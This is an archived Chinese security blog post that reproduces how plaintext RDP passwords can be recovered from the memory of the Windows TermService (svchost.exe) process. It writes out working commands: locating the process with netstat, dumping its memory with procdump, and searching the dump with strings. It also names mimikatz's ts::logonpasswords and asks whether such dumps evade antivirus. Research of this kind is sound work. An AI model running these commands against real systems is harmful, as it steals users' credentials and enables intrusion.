---
title: 从svchost.exe转储RDP在线用户的明文密码 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/dump-plaintext-credentials-from-termservice
published_at: '2021-05-20'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- 明文
summary: 推特上看到一篇推文 他发现了在远程桌面服务的内存中存储了用户明文密码，本文复现下。
license: 版权归原作者所有
content_hash: sha256:bcb98f34ff571f12ed7a66faa32e35fdc66dd38974f77112b4614ff8a6fbf604
---

> **原文标题**：从svchost.exe转储RDP在线用户的明文密码 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/dump-plaintext-credentials-from-termservice>
> **发布日期**：2021-05-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# 从svchost.exe转储RDP在线用户的明文密码

推特上看到一篇推文 他发现了在远程桌面服务的内存中存储了用户明文密码，本文复现下。

Y4er2021年5月20日1 分钟阅读

[#明文](/tags/%E6%98%8E%E6%96%87/)

文章目录

[转储明文](#转储明文)[思考](#思考)

推特上看到[一篇推文](https://twitter.com/jonasLyk/status/1393058962942083076) 他发现了在远程桌面服务的内存中存储了用户明文密码，本文复现下。

## 转储明文

我有一台08的server，账号密码为`administrator admin08!@#`。使用3389登录

![image.png](./images/01.webp)

运行如下命令转储远程桌面服务的进程内存

```
netstat -nob | Select-String TermService -Context 1
.\procdump.exe -accepteula -ma 2812 rdp.dmp
```

然后用strings过滤字符串发现确实抓到了明文

```
strings -el rdp.dmp |grep admin08 -C3
```

![image.png](./images/02.webp)

mimikatz发布了一个[Pre-release版本](https://github.com/gentilkiwi/mimikatz/releases/tag/2.2.0-20210518)，提供了`ts::logonpasswords`一键抓取，不过在2008上不起作用，等待本杰明继续更新。

![image.png](./images/03.webp)

## 思考

其他进程中是否还有明文保存？转储远程桌面服务进程的内存是不是不会被杀软拦截了？~~Windows是不是不安全了？~~

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**asp.net无法getshell的一些解决办法**](/posts/aspnet-getshell-tips/)

[下一篇 →**使用C#开发IIS模块后门**](/posts/using-csharp-to-develop-the-iis-module-backdoor/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2023年9月1日1 分钟阅读

## [devtunnel 微软的隧道工具](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

当我本地有个python起的web服务时，可以通过devtunnel转发出去。

[#devtunnel](/tags/devtunnel/)[#隧道](/tags/%E9%9A%A7%E9%81%93/)[#工具](/tags/%E5%B7%A5%E5%85%B7/)

[→](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年9月30日2 分钟阅读

## [梦游一次从jmx到rce](/posts/from-jmx-to-rce/)

service:jmx:rmi:///jndi/rmi://1.1.1.157:9003/jmxrmi jconsole连上去之后发现一些敏感的账号密码。

[#jmx](/tags/jmx/)[#RCE](/tags/RCE/)[#pentest](/tags/pentest/)

[→](/posts/from-jmx-to-rce/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年8月24日1 分钟阅读

## [Tomcat Upgrade Memshell](/posts/tomcat-upgrade-memshell/)

需要加一个Upgrade等于hello的头，并且Connection要为Upgrade。

[#Tomcat](/tags/Tomcat/)[#Java](/tags/Java/)[#shell](/tags/shell/)

[→](/posts/tomcat-upgrade-memshell/)
